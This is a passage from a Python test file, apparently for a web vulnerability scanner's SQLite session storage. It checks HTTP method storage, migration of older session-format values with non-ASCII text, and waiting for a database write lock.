    # A method is compared with the stored form
    assert [request.url async for request, _ in persister.get_links()] == []
    async with persister._engine.begin() as conn:  # pylint: disable=protected-access
        result = await conn.execute(select(persister.paths.c.method).order_by(persister.paths.c.path_id))
        assert [row[0] for row in result.fetchall()] == ["POST", method]
        result = await conn.execute(text(f"SELECT method, enctype, encoding FROM {persister.paths.name}"))
        for row in result.fetchall():
            assert all(value.isascii() and value.isprintable() for value in row), row
    await persister.close()


@pytest.mark.asyncio
async def test_format_6_session_gets_its_short_values_encoded(tmp_path):
    db_file = tmp_path / "crawl.db"
    persister = SqlPersister(str(db_file))
    await persister.create()
    await persister.set_root_url("http://perdu.com/")
    get_request = Request("http://perdu.com/a?b=c")
    upload = Request("http://perdu.com/up", method="POST", file_params=[["f", ("a.bin", b"\x00", "image/png")]])
    for request in (get_request, upload):
        await persister.save_request(request, Response(httpx2.Response(200, text="OK"), request.url))
    # Turn the session into what format 6 wrote: the values as they are
    async with persister._engine.begin() as conn:  # pylint: disable=protected-access
        await conn.execute(
            text(f"UPDATE {persister.paths.name} SET enctype = :e, encoding = :c WHERE method = 'POST'"),
            {"e": "multipart/form-data; x=50%é", "c": "latiné"},
        )
        await conn.execute(text(f"UPDATE {persister.params.name} SET meta = :m WHERE type = 'FILE'"), {"m": "a/b%20c"})
        await conn.execute(
            persister.scan_infos.update().where(
                persister.scan_infos.c.key == sql_persister.SESSION_FORMAT_KEY
            ).values(value="6")
        )
    await persister.close()

    persister = SqlPersister(str(db_file))
    await persister.create()
    # pylint: disable-next=protected-access
    assert await persister._get_session_format() == sql_persister.SESSION_FORMAT

    assert [request.url async for request, _ in persister.get_links()] == ["http://perdu.com/a?b=c"]
    reloaded = [request async for request, _ in persister.get_forms()][0]
    assert reloaded.enctype == "multipart/form-data; x=50%é"
    assert reloaded.encoding == "latiné"
    assert reloaded.file_params == [["f", ("a.bin", b"\x00", "a/b%20c")]]
    await persister.close()


@pytest.mark.asyncio
async def test_write_waits_longer_than_the_sqlite_default_for_the_lock(tmp_path):
    # SQLite's default is to wait 5 seconds for a write lock: a busy scan went over it ("database is locked")
    db_path = tmp_path / "locked.db"
    persister = SqlPersister(str(db_path))
    await persister.create()
    await persister.set_root_url("http://perdu.com/")

    holder = sqlite3.connect(db_path, check_same_thread=False)
    holder.execute("BEGIN IMMEDIATE")  # takes the write lock

    loop = asyncio.get_running_loop()
    # Released after 6 seconds, from another thread like another connection of the pool would
    release = loop.call_later(6, lambda: loop.run_in_executor(None, holder.commit))
    try:
        request = Request("http://perdu.com/?k=v")
        response = Response(httpx2.Response(200, text="Hello"), "http://perdu.com/?k=v")
        await persister.add_payload(
            payload_type="vulnerability", module="xss", category="Cross Site Scripting", level=2,
            request=request, parameter="k", info="found", wstg=[], response=response,
        )
    finally:
        release.cancel()
        holder.rollback()
        holder.close()

    payloads = [__ async for __ in persister.get_payloads()]
    assert len(payloads) == 1
    await persister.close()
